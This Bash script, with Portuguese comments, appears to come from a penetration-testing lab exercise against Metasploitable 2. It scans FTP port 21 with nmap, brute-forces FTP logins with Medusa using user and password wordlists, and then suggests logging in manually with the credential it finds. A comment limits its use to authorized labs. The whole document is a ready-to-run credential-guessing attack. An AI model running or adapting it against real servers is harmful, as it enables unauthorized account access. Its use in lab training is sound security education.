#!/bin/bash
# ============================================================
# Cenário 1: Brute Force em FTP (Metasploitable 2)
# ============================================================
# ATENÇÃO: execute apenas em laboratório controlado/autorizado.

ALVO="<IP_do_Metasploitable2>"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[1/3] Verificando se o serviço FTP (porta 21) está ativo..."
nmap -sV -p 21 "$ALVO"

echo "[2/3] Executando força bruta no FTP com Medusa..."
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M ftp \
       -t 4

echo "[3/3] Validando manualmente a credencial encontrada..."
echo "Exemplo: ftp $ALVO  (depois informe usuário e senha encontrados)"
